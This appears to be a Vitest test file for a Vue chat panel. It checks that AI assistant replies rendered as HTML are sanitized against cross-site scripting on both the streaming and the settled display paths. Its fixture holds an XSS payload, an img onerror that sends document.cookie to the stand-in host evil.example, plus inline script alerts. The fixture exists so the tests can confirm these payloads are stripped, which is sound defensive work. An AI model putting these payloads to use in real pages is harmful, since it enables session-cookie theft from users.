/**
 * What an AI reply is allowed to put in the page (KOL-176).
 *
 * The panel renders an assistant message as HTML — twice over, on two separate
 * `v-html` bindings: the settled message in the transcript, and the buffer as
 * it streams. Both used to be `marked.parse(text)` with nothing between them
 * and the DOM.
 *
 * A model's reply is not trusted input in a multi-tenant product. It is the
 * one place where workspace *content* comes back as *markup*: the tools quote
 * entity titles, summaries and block text into the reply, and in a workspace
 * with invites (KOL-124) that text was written by somebody else. A block
 * holding `<img src=x onerror=…>`, echoed back in an answer, used to execute
 * in the reader's session — no write needed, just a question about the entity.
 *
 * Both paths go through lib/markdown.js now. The allowlist itself is pinned in
 * lib/markdown.test.js; what is pinned here is that *both* bindings use it, and
 * that ordinary markdown in a reply still renders.
 *
 * Falsification: hand either binding `marked.parse(…)` again and the matching
 * case fails on the handler it renders.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { mount, flushPromises } from '@vue/test-utils';
import ChatPanel from './ChatPanel.vue';
import { getProviders, streamChat } from '../api/chat.js';

vi.mock('../api/chat.js', () => ({
  getProviders: vi.fn(),
  streamChat: vi.fn(),
}));

vi.mock('../api/conversations.js', () => ({
  listConversations: vi.fn(async () => []),
  createConversation: vi.fn(async () => ({ _id: 'c1', provider: 'anthropic', model: 'a-model', title: '' })),
  getConversation: vi.fn(),
  renameConversation: vi.fn(),
  deleteConversation: vi.fn(),
  generateTitle: vi.fn(async () => ({ title: 'A title' })),
}));

const HOSTILE = [
  'Here is what the entity says:',
  '',
  '<img src="x" onerror="fetch(\'https://evil.example/\' + document.cookie)">',
  '<script>alert(1)</script>',
  '',
  '**That is all.**',
].join('\n');

beforeEach(() => {
  vi.clearAllMocks();
  localStorage.setItem('INLINE_EDIT_LOG_LEVEL', 'off');
  localStorage.setItem('CHAT_PANEL_LOG_LEVEL', 'off');
  getProviders.mockResolvedValue([
    { id: 'anthropic', name: 'Anthropic', defaultModel: 'a-model', models: ['a-model'] },
  ]);
});

/** A promise this test settles by hand, so a reply can sit half-streamed. */
function deferred() {
  let settle;
  const promise = new Promise((resolve) => { settle = resolve; });
  return { promise, settle };
}

/**
 * Mounts the panel, sends a question, and leaves the reply mid-stream.
 * `release()` finishes it, which is what moves the text onto the settled path.
 */
async function askAndStream(reply, question = 'What does the entity say?') {
  const held = deferred();
  streamChat.mockImplementation(async function* () {
    yield { type: 'delta', content: reply };
    await held.promise;
    yield { type: 'done' };
  });

  const wrapper = mount(ChatPanel, { props: { open: true } });
  await flushPromises();

  await wrapper.get('.chat-input').setValue(question);
  await wrapper.get('.send-btn').trigger('click');
  await flushPromises();

  return {
    wrapper,
    release: async () => {
      held.settle();
      await flushPromises();
    },
  };
}

const assistantHtml = (wrapper) => wrapper.get('.chat-msg.assistant .msg-content').html();

describe('ChatPanel assistant markdown', () => {
  it('sanitizes the reply while it is still streaming', async () => {
    const { wrapper } = await askAndStream(HOSTILE);

    // The streaming message is the one on screen: the buffer is not pushed
    // into `messages` until the stream is done.
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<img');
    expect(wrapper.text()).toContain('Here is what the entity says:');
  });

  it('sanitizes the reply once it has settled into the transcript', async () => {
    const { wrapper, release } = await askAndStream(HOSTILE);
    await release();

    // Streaming is over, so this is the stored message, rendered by the other
    // binding.
    expect(wrapper.find('.cursor').exists()).toBe(false);
    const html = assistantHtml(wrapper);
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('evil.example');
    expect(html).toContain('<strong>That is all.</strong>');
  });

  it('still renders ordinary markdown in a reply', async () => {
    const { wrapper, release } = await askAndStream([
      '### Three gauges',
      '',
      '1. broad',
      '2. standard',
      '',
      '```js',
      'const gauge = 1676;',
      '```',
      '',
      'See [the entity](/entities/abc).',
    ].join('\n'));
    await release();

    const html = assistantHtml(wrapper);
    expect(html).toContain('<h3>Three gauges</h3>');
    expect(html).toContain('<li>broad</li>');
    expect(html).toContain('class="language-js"');
    expect(html).toContain('href="/entities/abc"');
  });

  it('leaves the question the user typed as text, not markup', async () => {
    const typed = '**bold** <img src=x onerror="alert(1)">';
    const { wrapper } = await askAndStream('Fine.', typed);

    // The user's own message is interpolated, not `v-html`'d — it must stay
    // that way, and a test here is cheaper than noticing later.
    const user = wrapper.get('.chat-msg.user .msg-content');
    expect(user.html()).not.toContain('<strong>');
    expect(user.html()).not.toContain('<img');
    expect(user.text()).toBe(typed);
  });
});
